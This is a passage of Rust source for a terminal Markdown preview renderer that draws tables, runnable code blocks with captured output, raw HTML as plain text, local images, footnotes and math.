            spans.push(bar.clone());
            // The glyph takes the row's first cell, where a click on it is
            // looked for, so inside a quote it stands in for the outer bar.
            if i == 0 && runnable.is_some() {
                spans[0] = play.clone();
            }
            match highlighted.as_ref().and_then(|h| h.get(i)) {
                Some(hi) if !hi.is_empty() => spans.extend(code_line_spans(line, hi, code_fg)),
                _ => spans.push(Span::styled(line.to_string(), Style::default().fg(code_fg))),
            }
            if !self.in_footnotes {
                self.code_anchors
                    .push((self.code_first + i, self.out.len()));
            }
            self.out.push(Line::from(spans));
        }
        if let Some(r) = runnable {
            self.push_output_box(&bar, &r);
            self.runnables.push(r);
        }
        self.out.push(Line::default());
    }

    /// The captured output of `r`'s last run, under its fence (#354).
    ///
    /// Nothing is emitted when the block has not been run this session,
    /// which is why a document that has never been run renders exactly as
    /// it did before this existed. The rows carry the same bar glyph as the
    /// code above them, so the box reads as belonging to the block rather
    /// than as prose that happens to follow it.
    fn push_output_box(&mut self, bar: &Span<'static>, r: &MdRunnable) {
        let Some(out) = self.outputs.get(&r.lines.0) else {
            return;
        };
        // Inside a quote the box keeps the quote's bars too, like its code.
        let mut lead = self.quote_bars();
        lead.push(bar.clone());
        let row = |rest: Vec<Span<'static>>| Line::from([lead.clone(), rest].concat());
        let dim = Style::default().fg(self.theme.ui(Color::Rgb(0x9a, 0x9a, 0x9a)));
        // The status says which of the three things happened, because they
        // are genuinely different: it finished well, it finished badly, or
        // croft stopped waiting while it kept running.
        let status = if out.timed_out {
            Span::styled(
                " still running".to_string(),
                Style::default().fg(self.theme.ui(Color::Rgb(0xeb, 0xcb, 0x8b))),
            )
        } else {
            match out.exit {
                Some(0) | None => Span::styled(" ok".to_string(), dim),
                Some(code) => Span::styled(
                    format!(" exit {code}"),
                    Style::default()
                        .fg(self.theme.ui(Color::Rgb(0xff, 0x5f, 0x5f)))
                        .add_modifier(Modifier::BOLD),
                ),
            }
        };
        self.out.push(row(vec![
            Span::styled("Output".to_string(), dim.add_modifier(Modifier::BOLD)),
            status,
        ]));

        let lines: Vec<&str> = out.text.lines().collect();
        // The LAST rows, not the first: a build's interesting part is its
        // end, and the pane still holds the whole thing.
        let skipped = lines.len().saturating_sub(OUTPUT_ROWS);
        if skipped > 0 {
            self.out.push(row(vec![Span::styled(
                format!("… {skipped} earlier line(s)"),
                dim,
            )]));
        }
        let mut style = crate::ansi_text::AnsiStyle::default();
        for line in &lines[skipped..] {
            self.out
                .push(row(output_spans(line, &mut style, self.theme)));
        }
        if out.timed_out {
            self.out.push(row(vec![Span::styled(
                "croft stopped waiting; the block is still running in its pane".to_string(),
                dim,
            )]));
        }
    }

    fn push_table_cell_span(&mut self, text: &str, style: Style) {
        if let Some(rows) = self.table.as_mut()
            && let Some(cell) = rows.last_mut().and_then(|row| row.last_mut())
        {
            push_table_span(cell, text, style, self.open_link);
        }
    }

    fn push_table_line(&mut self, row_spans: Vec<TableSpan>) {
        let row_spans = match self.max_width {
            Some(limit) => {
                clip_table_spans(row_spans, limit, Style::default().fg(self.theme.ui(DIM)))
            }
            None => row_spans,
        };
        let line_idx = self.out.len();
        let mut spans = Vec::with_capacity(row_spans.len());
        for ts in row_spans {
            if let Some(link_idx) = ts.link
                && let Some(link) = self.links.links.get_mut(link_idx)
            {
                link.spans.push((line_idx, spans.len()));
            }
            spans.push(Span::styled(ts.text, ts.style));
        }
        self.out.push(Line::from(spans));
    }

    fn end_table(&mut self) {
        let Some(rows) = self.table.take() else {
            return;
        };
        let aligns = std::mem::take(&mut self.table_aligns);
        if rows.is_empty() {
            return;
        }
        let cols = rows.iter().map(Vec::len).max().unwrap_or(0);
        if cols == 0 {
            return;
        }
        // Widths in screen cells, not characters (#861): the preview paints
        // `食費` across four cells, and padding it as two pushed that row's
        // `│` two columns right of every other row's. Each cell is measured
        // once, for both its column's width and its own wrapping/padding.
        let cell_widths: Vec<Vec<usize>> = rows
            .iter()
            .map(|row| {
                row.iter()
                    .map(|cell| {
                        let plain: String = cell.iter().map(|s| s.text.as_str()).collect();
                        cells(&plain)
                    })
                    .collect()
            })
            .collect();
        let mut natural = vec![0usize; cols];
        for row in &cell_widths {
            for (i, w) in row.iter().enumerate() {
                natural[i] = natural[i].max(*w);
            }
        }
        let quote = self.quote_bars();
        let quote_spans: Vec<TableSpan> = quote
            .iter()
            .map(|s| TableSpan {
                text: s.content.to_string(),
                style: s.style,
                link: None,
            })
            .collect();
        let quote_width: usize = quote_spans.iter().map(|s| cells(&s.text)).sum();
        let table_budget = self.max_width.map(|w| w.saturating_sub(quote_width));
        let widths = fit_table_widths(&natural, table_budget);
        let seam_style = Style::default().fg(self.theme.ui(DIM));
        for (r, row) in rows.iter().enumerate() {
            let base_style = if r == 0 {
                Style::default()
                    .fg(self.theme.ui(FG))
                    .add_modifier(Modifier::BOLD)
            } else {
                Style::default().fg(self.theme.ui(FG))
            };
            // Word-wrap each cell inside its fitted column width (#1056).
            let wrapped_cols: Vec<Vec<(Vec<TableSpan>, usize)>> = (0..cols)
                .map(|i| {
                    let cell = row.get(i).map(Vec::as_slice).unwrap_or(&[]);
                    let nat = cell_widths[r].get(i).copied().unwrap_or(0);
                    wrap_cell_spans(cell, nat, widths[i])
                })
                .collect();
            let row_lines = wrapped_cols.iter().map(Vec::len).max().unwrap_or(1).max(1);
            for sub in 0..row_lines {
                let mut line_spans = quote_spans.clone();
                for (i, &width) in widths.iter().enumerate() {
                    if i > 0 {
                        line_spans.push(TableSpan {
                            text: String::from(" \u{2502} "),
                            style: seam_style,
                            link: None,
                        });
                    }
                    let (sub_spans, used) = wrapped_cols[i]
                        .get(sub)
                        .map(|(s, w)| (s.as_slice(), *w))
                        .unwrap_or((&[], 0));
                    let pad = width.saturating_sub(used);
                    // The delimiter row's colons place the text in its column;
                    // a centred cell's odd cell of slack goes on the right.
                    let (left, right) = match aligns.get(i) {
                        Some(Alignment::Right) => (pad, 0),
                        Some(Alignment::Center) => (pad / 2, pad - pad / 2),
                        Some(Alignment::Left | Alignment::None) | None => (0, pad),
                    };
                    if left > 0 {
                        line_spans.push(TableSpan {
                            text: " ".repeat(left),
                            style: base_style,
                            link: None,
                        });
                    }
                    for sp in sub_spans {
                        let style = if r == 0 {
                            sp.style.add_modifier(Modifier::BOLD)
                        } else {
                            sp.style
                        };
                        line_spans.push(TableSpan {
                            text: sp.text.clone(),
                            style,
                            link: sp.link,
                        });
                    }
                    if right > 0 {
                        line_spans.push(TableSpan {
                            text: " ".repeat(right),
                            style: base_style,
                            link: None,
                        });
                    }
                }
                self.push_table_line(line_spans);
            }
            if r == 0 {
                // Header separator: ─ runs joined by ┼ at each column seam,
                // sized to the fitted column widths (#1056).
                let mut sep = quote_spans.clone();
                for (i, width) in widths.iter().enumerate() {
                    if i > 0 {
                        sep.push(TableSpan {
                            text: String::from("\u{2500}\u{253c}\u{2500}"),
                            style: seam_style,
                            link: None,
                        });
                    }
                    sep.push(TableSpan {
                        text: "\u{2500}".repeat(*width),
                        style: seam_style,
                        link: None,
                    });
                }
                self.push_table_line(sep);
            }
        }
        self.out.push(Line::default());
    }

    /// Render a raw HTML fragment as terminal text. HTML images are labels
    /// only, and anchors go through the usual Markdown destination checks.
    fn render_html(&mut self, html: &str, block: bool) {
        use html5gum::{DefaultEmitter, Token, Tokenizer};
        if self.suppress_inline {
            return;
        }
        let mut emitter = DefaultEmitter::default();
        emitter.naively_switch_states(true);
        for token in Tokenizer::new_with_emitter(html, emitter).flatten() {
            if let Some(hidden) = &self.html_hidden {
                if matches!(token, Token::EndTag(ref t) if &t.name == hidden) {
                    self.html_hidden = None;
                }
                continue;
            }
            let (name, closing) = match token {
                Token::String(s) => {
                    if self.html_pre > 0 && self.table.is_none() {
                        let raw = String::from_utf8_lossy(&s);
                        self.emit_html_pre_text(&raw, block);
                    } else {
                        let text = String::from_utf8_lossy(&s).replace(char::is_control, " ");
                        let text = if self.cur.is_empty() {
                            text.trim_start()
                        } else {
                            &text
                        };
                        if !text.is_empty() {
                            self.html_text(text, self.inline_style(), block);
                        }
                    }
                    continue;
                }
                Token::StartTag(tag) => {
                    let attr = |key: &[u8]| {
                        tag.attributes
                            .get(key)
                            .map(|v| String::from_utf8_lossy(v).replace(char::is_control, " "))
                            .unwrap_or_default()
                    };
                    match tag.name.as_slice() {
                        b"img" => {
                            let alt = attr(b"alt");
                            let src = attr(b"src");
                            let mut label = String::from("\u{f03e}");
                            if !alt.is_empty() {
                                label.push_str(&format!(" {alt}"));
                            }
                            if !src.is_empty() {
                                label.push_str(&format!(" ({src})"));
                            }
                            let style = Style::default()
                                .fg(self.theme.ui(DIM))
                                .add_modifier(Modifier::ITALIC);
                            self.html_text(&label, style, block);
                            continue;
                        }
                        b"br" | b"hr" => {
                            if self.table.is_some() {
                                self.push_table_cell_span(" ", self.inline_style());
                            } else {
                                self.flush_line();
                                if tag.name.as_slice() == b"hr" {
                                    self.html_text(
                                        &"\u{2500}".repeat(RULE_COLS),
                                        Style::default().fg(self.theme.ui(DIM)),
                                        block,
                                    );
                                    self.flush_line();
                                }
                            }
                            continue;
                        }
                        _ if tag.self_closing => continue,
                        b"style" | b"script" => self.html_hidden = Some(tag.name.clone()),
                        b"a" if self.open_link.is_none() => {
                            let dest = attr(b"href");
                            if !dest.is_empty() {
                                self.link += 1;
                                self.html_link = true;
                                self.open_link = Some(self.links.links.len());
                                self.links.links.push(MdLink {
                                    dest,
                                    spans: Vec::new(),
                                });
                            }
                        }
                        _ => {}
                    }
                    (tag.name, false)
                }
                Token::EndTag(tag) => (tag.name, true),
                _ => continue,
            };
            let name = name.as_slice();
            if self.table.is_none()
                && matches!(
                    name,
                    b"p" | b"div"
                        | b"details"
                        | b"summary"
                        | b"tr"
                        | b"blockquote"
                        | b"pre"
                        | b"li"
                        | b"h1"
                        | b"h2"
                        | b"h3"
                        | b"h4"
                        | b"h5"
                        | b"h6"
                )
            {
                self.flush_line();
                if !closing && matches!(name, b"summary" | b"li") {
                    let marker = if name == b"summary" { "▸ " } else { "• " };
                    self.html_text(marker, Style::default().fg(self.theme.accent()), block);
                }
            }
            if name == b"pre" {
                self.html_pre_start = !closing;
            }
            let depth = match name {
                b"strong" | b"b" | b"summary" | b"h1" | b"h2" | b"h3" | b"h4" | b"h5" | b"h6" => {
                    &mut self.bold
                }
                b"i" | b"em" => &mut self.italic,
                b"u" => &mut self.underline,
                b"del" | b"s" | b"strike" => &mut self.strike,
                b"kbd" | b"code" => &mut self.html_code,
                b"pre" => &mut self.html_pre,
                b"a" if closing && self.html_link => {
                    self.open_link = None;
                    self.html_link = false;
                    &mut self.link
                }
                _ => continue,
            };
            if closing {
                *depth = depth.saturating_sub(1);
            } else {
                *depth += 1;
            }
        }
    }

    fn emit_html_pre_text(&mut self, raw: &str, block: bool) {
        let mut sanitized = String::with_capacity(raw.len());
        let mut chars = raw.chars().peekable();
        while let Some(ch) = chars.next() {
            match ch {
                '\r' => {
                    if chars.peek() == Some(&'\n') {
                        chars.next();
                    }
                    sanitized.push('\n');
                }
                '\n' => sanitized.push('\n'),
                '\t' => sanitized.push_str("    "),
                c if c.is_control() => sanitized.push(' '),
                c => sanitized.push(c),
            }
        }
        let mut text = sanitized.as_str();
        if self.html_pre_start {
            if let Some(stripped) = text.strip_prefix('\n') {
                text = stripped;
            }
            self.html_pre_start = false;
        }
        let style = self.inline_style();
        for (idx, line) in text.split('\n').enumerate() {
            if idx > 0 {
                if self.cur.is_empty() {
                    if block && !self.html_block_emitted {
                        self.ensure_blank();
                        self.html_block_emitted = true;
                    }
                    self.out.push(Line::default());
                } else {
                    self.flush_line();
                }
            }
            if !line.is_empty() {
                self.html_text(line, style, block);
            }
        }
    }

    fn html_text(&mut self, text: &str, style: Style, block: bool) {
        if self.table.is_some() {
            self.push_table_cell_span(text, style);
        } else {
            if block && !self.html_block_emitted {
                self.ensure_blank();
                self.html_block_emitted = true;
            }
            self.push_text(text, style);
        }
    }
}

/// Render markdown `text` into styled preview lines.
/// Image-less build: used by tests and any caller with no source
/// directory to resolve pictures against.
#[cfg_attr(not(any(test, feature = "test-hooks")), allow(dead_code))]
pub fn render_markdown(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
) -> Vec<Line<'static>> {
    render_markdown_with_images(text, theme, registry, None).0
}

/// Like [`render_markdown`], fitting tables to `max_width` screen cells
/// (#1056).
#[cfg_attr(not(any(test, feature = "test-hooks")), allow(dead_code))]
pub fn render_markdown_to_width(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    max_width: usize,
) -> Vec<Line<'static>> {
    render_markdown_mapped_at_width(
        text,
        theme,
        registry,
        None,
        BlockOutputs::new(),
        Some(max_width),
    )
    .0
}

/// Like [`render_markdown`], resolving local images against `base_dir`
/// into reserved blocks (#176).
pub fn render_markdown_with_images(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
) -> (Vec<Line<'static>>, Vec<MdImage>) {
    let (lines, images, _) =
        render_markdown_full(text, theme, registry, base_dir, BlockOutputs::new());
    (lines, images)
}

/// Like [`render_markdown_with_images`], fitting tables to `max_width` screen
/// cells when `Some` (#1056) and reporting whether any table was rendered.
pub fn render_markdown_with_images_at_width(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
    max_width: Option<usize>,
) -> (Vec<Line<'static>>, Vec<MdImage>, bool) {
    let (lines, images, _, _, _, has_tables) = render_markdown_mapped_at_width(
        text,
        theme,
        registry,
        base_dir,
        BlockOutputs::new(),
        max_width,
    );
    (lines, images, has_tables)
}

/// [`render_markdown_with_images`] plus the runnable fences (#353).
pub fn render_markdown_full(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
    outputs: BlockOutputs,
) -> (Vec<Line<'static>>, Vec<MdImage>, Vec<MdRunnable>) {
    let (lines, images, runnables, _, _) =
        render_markdown_mapped(text, theme, registry, base_dir, outputs);
    (lines, images, runnables)
}

/// [`render_markdown_full`] plus the source map scroll sync reads (#619)
/// and the links a click follows (#931).
pub fn render_markdown_mapped(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
    outputs: BlockOutputs,
) -> (
    Vec<Line<'static>>,
    Vec<MdImage>,
    Vec<MdRunnable>,
    SourceMap,
    MdLinks,
) {
    let (lines, images, runnables, source_map, links, _) =
        render_markdown_mapped_at_width(text, theme, registry, base_dir, outputs, None);
    (lines, images, runnables, source_map, links)
}

/// [`render_markdown_mapped`] with an optional preview content width for
/// table fitting (#1056), also reporting whether any table was rendered.
pub fn render_markdown_mapped_at_width(
    text: &str,
    theme: Theme,
    registry: &mut LangRegistry,
    base_dir: Option<&std::path::Path>,
    outputs: BlockOutputs,
    max_width: Option<usize>,
) -> (
    Vec<Line<'static>>,
    Vec<MdImage>,
    Vec<MdRunnable>,
    SourceMap,
    MdLinks,
    bool,
) {
    let mut source_map: Vec<(usize, usize)> = Vec::new();
    // `$…$` and `$$…$$` math (#1564), as VS Code's preview and GitHub read
    // it; without the option a display block ran into one paragraph line.
    // Front matter (#1385), YAML between `---` lines or TOML between `+++`
    // lines at the very top, is a block of its own rather than a rule, a
    // paragraph and a setext heading. GFM (#1386) only adds GitHub's alert
    // quotes (`> [!NOTE]`), reported as the quote's kind with the marker
    // stripped.
    let options = Options::ENABLE_TABLES
        | Options::ENABLE_STRIKETHROUGH
        | Options::ENABLE_TASKLISTS
        | Options::ENABLE_FOOTNOTES
        | Options::ENABLE_MATH
        | Options::ENABLE_YAML_STYLE_METADATA_BLOCKS
        | Options::ENABLE_PLUSES_DELIMITED_METADATA_BLOCKS
        | Options::ENABLE_GFM;
    let mut r = Renderer {
        theme,
        registry,
        out: Vec::new(),
        cur: Vec::new(),
        bold: 0,
        italic: 0,
        strike: 0,
        underline: 0,
        link: 0,
        heading: None,
        list_stack: Vec::new(),
        quotes: Vec::new(),
        pending_marker: None,
        code_block: None,
        code_info: String::new(),
        code_lines: (0, 0),
        code_first: 0,
        code_anchors: Vec::new(),
        runnables: Vec::new(),
        outputs,
        table: None,
        table_aligns: Vec::new(),
        max_width,
        has_tables: false,
        base_dir: base_dir.map(|p| p.to_path_buf()),
        images: Vec::new(),
        suppress_inline: false,
        links: MdLinks::default(),
        open_link: None,
        heading_text: String::new(),
        in_footnotes: false,
        html_code: 0,
        html_pre: 0,
        html_pre_start: false,
        html_hidden: None,
        html_link: false,
        html_block_emitted: false,
    };
    // Byte offset -> line, for the runnable fences' source ranges (#353).
    let line_starts: Vec<usize> = std::iter::once(0)
        .chain(text.match_indices('\n').map(|(i, _)| i + 1))
        .collect();
    let line_of = |offset: usize| {
        line_starts
            .partition_point(|&s| s <= offset)
            .saturating_sub(1)
    };
    let mut raw_html = String::new();
    for (event, range) in preview_events(text, options) {
        if r.html_hidden.is_some() {
            match event {
                Event::InlineHtml(ref html) => {
                    r.render_html(html, false);
                    continue;
                }
                Event::End(TagEnd::Paragraph | TagEnd::Heading(_) | TagEnd::TableCell) => {
                    r.html_hidden = None
                }
                _ => continue,
            }
        }
        // A block's start is an anchor: its source line, and the built line
        // its first output lands on once the arm below has pushed any blank
        // separator.
        let block_start = matches!(
            event,
            Event::Start(
                Tag::Heading { .. }
                    | Tag::Paragraph
                    | Tag::CodeBlock(_)
                    | Tag::Item
                    | Tag::BlockQuote(_)
                    | Tag::Table(_)
                    | Tag::HtmlBlock
            ) | Event::Rule
        );
        // A definition may start with a list, fence or table. Give the
        // number a row of its own before that block claims the list marker.
        if r.in_footnotes
            && r.pending_marker.is_some()
            && r.list_stack.is_empty()
            && (matches!(event, Event::Start(Tag::List(_)))
                || (block_start && !matches!(event, Event::Start(Tag::Paragraph))))
        {
            r.begin_content();
            r.flush_line();
        }
        let block_line = line_of(range.start);
        match event {
            Event::Start(tag) => match tag {
                Tag::Heading { level, .. } => {
                    r.ensure_blank();
                    r.heading = Some(level);
                }
                Tag::Paragraph if r.list_stack.is_empty() && r.quotes.is_empty() => {
                    r.ensure_blank();
                }
                Tag::CodeBlock(kind) => {
                    r.ensure_blank();
                    let lang = match &kind {
                        CodeBlockKind::Fenced(info) => lang_for_fence(info),
                        CodeBlockKind::Indented => None,
                    };
                    r.code_info = match &kind {
                        CodeBlockKind::Fenced(info) => info.to_string(),
                        CodeBlockKind::Indented => String::new(),
                    };
                    // The Start event's range spans the whole block, closer
                    // included.
                    r.code_lines = (
                        line_of(range.start),
                        line_of(range.end.saturating_sub(1)) + 1,
                    );
                    r.code_first =
                        r.code_lines.0 + usize::from(matches!(kind, CodeBlockKind::Fenced(_)));
                    r.code_block = Some((lang, String::new()));
                }
                Tag::List(start) => {
                    if r.list_stack.is_empty() {
                        r.ensure_blank();
                    } else {
                        r.flush_line();
                    }
                    r.list_stack.push(start);
                }
                Tag::Item => {
                    r.flush_line();
                    let marker = match r.list_stack.last_mut() {
                        Some(Some(n)) => {
                            let m = format!("{n}. ");
                            *n += 1;
                            m
                        }
                        _ => "\u{2022} ".to_string(),
                    };
                    r.pending_marker = Some(marker);
                }
                Tag::BlockQuote(kind) => {
                    r.ensure_blank();
                    r.quotes.push(kind);
                    // A GitHub alert (#1386) opens with a title row in its
                    // colour where the source has the `[!KIND]` marker the
                    // parser strips. That row anchors the marker's line; the
                    // generic anchor below lands a row later on the same
                    // line, so the final dedup drops it. A list item opening
                    // on that line anchored it already, at the blank row the
                    // quote just put above its title, so that one goes.
                    if let Some(kind) = kind {
                        if !r.in_footnotes {
                            source_map.retain(|&(line, _)| line != block_line);
                            source_map.push((block_line, r.out.len()));
                        }
                        let (icon, title, colour) = alert_label(kind);
                        r.begin_content();
                        r.cur.push(Span::styled(
                            format!("{icon} {title}"),
                            Style::default()
                                .fg(theme.ui(colour))
                                .add_modifier(Modifier::BOLD),
                        ));
                        r.flush_line();
                    }
                }
                Tag::Emphasis => r.italic += 1,
                Tag::Strong => r.bold += 1,
                Tag::Strikethrough => r.strike += 1,
                Tag::Link { dest_url, .. } => {
                    r.link += 1;
                    r.open_link = Some(r.links.links.len());
                    r.links.links.push(MdLink {
                        dest: dest_url.to_string(),
                        spans: Vec::new(),
                    });
                }
                Tag::Image { dest_url, .. } => {
                    if r.table.is_some() {
                        let style = Style::default()
                            .fg(theme.ui(DIM))
                            .add_modifier(Modifier::ITALIC);
                        r.push_table_cell_span("\u{f03e} ", style);
                        r.push_table_cell_span(&format!("({dest_url}) "), style);
                    } else {
                        // Local, existing, decodable images reserve blank
                        // lines the app's inline-image overlay paints into
                        // (#176). Remote URLs and misses keep the labelled
                        // placeholder - the preview never fetches.
                        let local = (!dest_url.contains("://"))
                            .then(|| {
                                r.base_dir
                                    .as_ref()
                                    .map(|d| local_image_path(d, dest_url.as_ref()))
                            })
                            .flatten()
                            .flatten();
                        // Capped like the editor's image tab and the notebook
                        // viewer: the preview reads and decodes the whole file
                        // on the render thread, and any README could name a
                        // huge one.
                        let dims = local
                            .as_ref()
                            .filter(|p| {
                                std::fs::metadata(p).is_ok_and(|m| m.len() <= 25 * 1024 * 1024)
                            })
                            .and_then(|p| image::image_dimensions(p).ok())
                            .filter(|&(w, h)| u64::from(w) * u64::from(h) <= 64_000_000);
                        if let (Some(path), Some((px_w, px_h))) = (local, dims) {
                            if r.in_footnotes && r.pending_marker.is_some() {
                                r.begin_content();
                            }
                            r.ensure_blank();
                            // Cells are roughly twice as tall as wide; the
                            // preview column is ~72 cells. Clamped so a tall
                            // banner cannot swallow the viewport.
                            let rows = ((px_h as f32 / px_w.max(1) as f32) * 72.0 / 2.0)
                                .round()
                                .clamp(3.0, 18.0) as u16;
                            let first_line = r.out.len();
                            for _ in 0..rows {
                                r.out.push(Line::default());
                            }
                            r.images.push(MdImage {
                                first_line,
                                rows,
                                path,
                            });
                            r.suppress_inline = true;
                        } else {
                            // Through `push_span`, so a badge inside a link
                            // follows it.
                            let style = Style::default()
                                .fg(theme.ui(DIM))
                                .add_modifier(Modifier::ITALIC);
                            r.push_span(Span::styled("\u{f03e} ", style));
                            r.push_span(Span::styled(format!("({dest_url}) "), style));
                        }
                    }
                }
                Tag::Table(aligns) => {
                    r.ensure_blank();
                    r.table = Some(Vec::new());
                    r.table_aligns = aligns;
                    r.has_tables = true;
                }
                // Metadata for the site generator, not the page: hidden, as
                // VS Code's preview hides it.
                Tag::MetadataBlock(_) => r.suppress_inline = true,
                Tag::FootnoteDefinition(number) => {
                    if !r.in_footnotes {
                        r.in_footnotes = true;
                        r.ensure_blank();
                        r.out.push(Line::from(Span::styled(
                            "Footnotes",
                            Style::default()
                                .fg(theme.accent())
                                .add_modifier(Modifier::BOLD),
                        )));
                    }
                    r.pending_marker = Some(format!("{number}. "));
                }
                Tag::HtmlBlock => r.html_block_emitted = false,
                Tag::TableHead => {
                    if let Some(rows) = r.table.as_mut() {
                        rows.push(Vec::new());
                    }
                }
                Tag::TableRow => {
                    if let Some(rows) = r.table.as_mut() {
                        rows.push(Vec::new());
                    }
                }
                Tag::TableCell => {
                    if let Some(rows) = r.table.as_mut()
                        && let Some(row) = rows.last_mut()
                    {
                        row.push(Vec::new());
                    }
                }
                _ => {}
            },
            Event::End(tag) => match tag {
                TagEnd::Heading(_) => {
                    // A repeated slug gets `-1`, `-2`, as GitHub numbers them.
                    let base = heading_slug(&std::mem::take(&mut r.heading_text));
                    let mut slug = base.clone();
                    let mut n = 0;
                    while r.links.headings.iter().any(|(s, _)| *s == slug) {
                        n += 1;
                        slug = format!("{base}-{n}");
                    }
                    if !r.in_footnotes {
                        r.links.headings.push((slug, block_line));
                    }
                    r.flush_line();
                    r.heading = None;
                    r.out.push(Line::default());
                }
                TagEnd::Paragraph => {
                    r.flush_line();
                    if r.list_stack.is_empty() && r.quotes.is_empty() {
                        r.out.push(Line::default());
                    }
                }
                TagEnd::CodeBlock => r.end_code_block(),
                TagEnd::List(_) => {
                    r.flush_line();
                    r.list_stack.pop();
                    if r.list_stack.is_empty() {
                        r.out.push(Line::default());
                    }
                }
                TagEnd::Item => r.flush_line(),
                TagEnd::BlockQuote(_) => {
                    r.flush_line();
                    r.quotes.pop();
                    if r.quotes.is_empty() {
                        r.out.push(Line::default());
                    }
                }
                TagEnd::Emphasis => r.italic = r.italic.saturating_sub(1),
                TagEnd::Strong => r.bold = r.bold.saturating_sub(1),
                TagEnd::Strikethrough => r.strike = r.strike.saturating_sub(1),
                TagEnd::Link => {
                    r.link = r.link.saturating_sub(1);
                    r.open_link = None;
                    // Links inside tables record their spans at `end_table`;
                    // empty links anywhere are pruned after the loop.
                    if r.table.is_none() && r.links.links.last().is_some_and(|l| l.spans.is_empty())
                    {
                        r.links.links.pop();
                    }
                }
                TagEnd::Image | TagEnd::MetadataBlock(_) => r.suppress_inline = false,
                TagEnd::FootnoteDefinition => {
                    if r.pending_marker.is_some() {
                        r.begin_content();
                    }
                    r.flush_line();
                }
                TagEnd::HtmlBlock => {
                    r.render_html(&raw_html, true);
                    raw_html.clear();
                    r.html_hidden = None;
                    r.html_pre = 0;
                    r.html_pre_start = false;
                    r.flush_line();
                    if r.html_block_emitted {
                        r.html_block_emitted = false;
                        if r.out.last().is_some_and(|l| !l.spans.is_empty()) {
                            r.out.push(Line::default());
                        }
                    }
                }
                TagEnd::Table => r.end_table(),
                _ => {}
            },
            Event::Text(text) => {
                if r.suppress_inline {
                } else if let Some((_, buf)) = r.code_block.as_mut() {
                    buf.push_str(&text);
                } else if r.table.is_some() {
                    let style = r.inline_style();
                    r.push_table_cell_span(&text, style);
                } else {
                    if r.heading.is_some() {
                        r.heading_text.push_str(&text);
                    }
                    let style = r.inline_style();
                    r.push_text(&text, style);
                }
            }
            Event::Code(code) => {
                if r.suppress_inline {
                } else if r.table.is_some() {
                    r.push_table_cell_span(&code, Style::default().fg(theme.ui(CODE)));
                } else {
                    if r.heading.is_some() {
                        r.heading_text.push_str(&code);
                    }
                    r.push_span(Span::styled(
                        code.to_string(),
                        Style::default().fg(theme.ui(CODE)),
                    ));
                }
            }
            Event::InlineMath(tex) => {
                let text = crate::tex_text::to_unicode(&tex).replace('\n', " ");
                if r.suppress_inline {
                } else if r.table.is_some() {
                    let style = r.inline_style().add_modifier(Modifier::ITALIC);
                    r.push_table_cell_span(&text, style);
                } else {
                    let style = r.inline_style().add_modifier(Modifier::ITALIC);
                    r.push_text(&text, style);
                }
            }
            // A display block keeps its own lines, indented like a quote of
            // the paragraph it sits in, one per `\\` row.
            Event::DisplayMath(tex) => {
                let text = crate::tex_text::to_unicode(&tex);
                if r.suppress_inline {
                } else if r.table.is_some() {
                    let style = r.inline_style().add_modifier(Modifier::ITALIC);
                    r.push_table_cell_span(&text.replace('\n', " "), style);
                } else {
                    r.flush_line();
                    let style = Style::default()
                        .fg(theme.ui(FG))
                        .add_modifier(Modifier::ITALIC);
                    for row in text.lines() {
                        r.begin_content();
                        r.cur.push(Span::raw(MATH_INDENT));
                        r.cur.push(Span::styled(row.to_string(), style));
                        r.flush_line();
                    }
                }
            }
            Event::SoftBreak => {
                if !r.suppress_inline {
                    let style = r.inline_style();
                    if r.table.is_some() {
                        r.push_table_cell_span(" ", style);
                    } else if r.html_pre > 0 {
                        r.flush_line();
                    } else {
                        r.push_text(" ", style);
                    }
                }
            }
            Event::HardBreak => {
                if !r.suppress_inline {
                    if r.table.is_some() {
                        let style = r.inline_style();
                        r.push_table_cell_span(" ", style);
                    } else {
                        r.flush_line();
                    }
                }
            }
            Event::Rule => {
                r.ensure_blank();
                r.out.push(Line::from(Span::styled(
                    "\u{2500}".repeat(RULE_COLS),
                    Style::default().fg(theme.ui(DIM)),
                )));
                r.out.push(Line::default());
            }
            Event::TaskListMarker(checked) => {
                r.pending_marker = Some(if checked {
                    "\u{2611} ".to_string()
                } else {
                    "\u{2610} ".to_string()
                });
            }
            Event::FootnoteReference(num) => {
                if !r.suppress_inline {
                    let badge = format!("[{num}]");
                    let style = Style::default().fg(theme.accent());
                    if r.table.is_some() {
                        r.push_table_cell_span(&badge, style);
                    } else {
                        r.push_span(Span::styled(badge, style));
                    }
                }
            }
            Event::Html(html) => raw_html.push_str(&html),
            Event::InlineHtml(html) => r.render_html(&html, false),
        }
        if block_start && !r.in_footnotes {
            let row = r.out.len() + usize::from(!r.cur.is_empty());
            source_map.push((block_line, row));
        }
    }
    r.flush_line();
    // Trim the leading/trailing blank separators so the preview starts at
    // the first real line - shifting the image anchors with the front
    // trim, and never eating a trailing image's RESERVED blanks.
    let reserved_end = r
        .images
        .iter()
        .map(|i| i.first_line + i.rows as usize)
        .max()
        .unwrap_or(0);
    source_map.append(&mut r.code_anchors);
    source_map.sort_unstable();
    let mut removed_front = 0usize;
    // Runnables are anchored to a row exactly as images are, so the guard
    // and the shift below have to cover both. They did not: a runnable's
    // `first_line` survived the trim unshifted, so an empty leading block
    // quote moved the fence up a row while the glyph's recorded row stayed
    // put, and a preview click landed on the wrong line.
    while r.out.first().is_some_and(|l| l.spans.is_empty())
        && r.images
            .first()
            .is_none_or(|i| removed_front < i.first_line)
        && r.runnables
            .first()
            .is_none_or(|b| removed_front < b.first_line)
    {
        r.out.remove(0);
        removed_front += 1;
    }
    for img in &mut r.images {
        img.first_line -= removed_front;
    }
    for anchor in &mut source_map {
        anchor.1 = anchor.1.saturating_sub(removed_front);
    }
    for run in &mut r.runnables {
        run.first_line -= removed_front;
    }
    r.links.links.retain(|l| !l.spans.is_empty());
    for link in &mut r.links.links {
        for span in &mut link.spans {
            span.0 -= removed_front;
        }
    }
    while r.out.len() > reserved_end.saturating_sub(removed_front)
        && r.out.last().is_some_and(|l| l.spans.is_empty())
    {
        r.out.pop();
    }
    // Anchors must ascend in both coordinates for interpolation; a nested
    // block that starts on its parent's line would repeat it, so keep the
    // first of any run that does not advance.
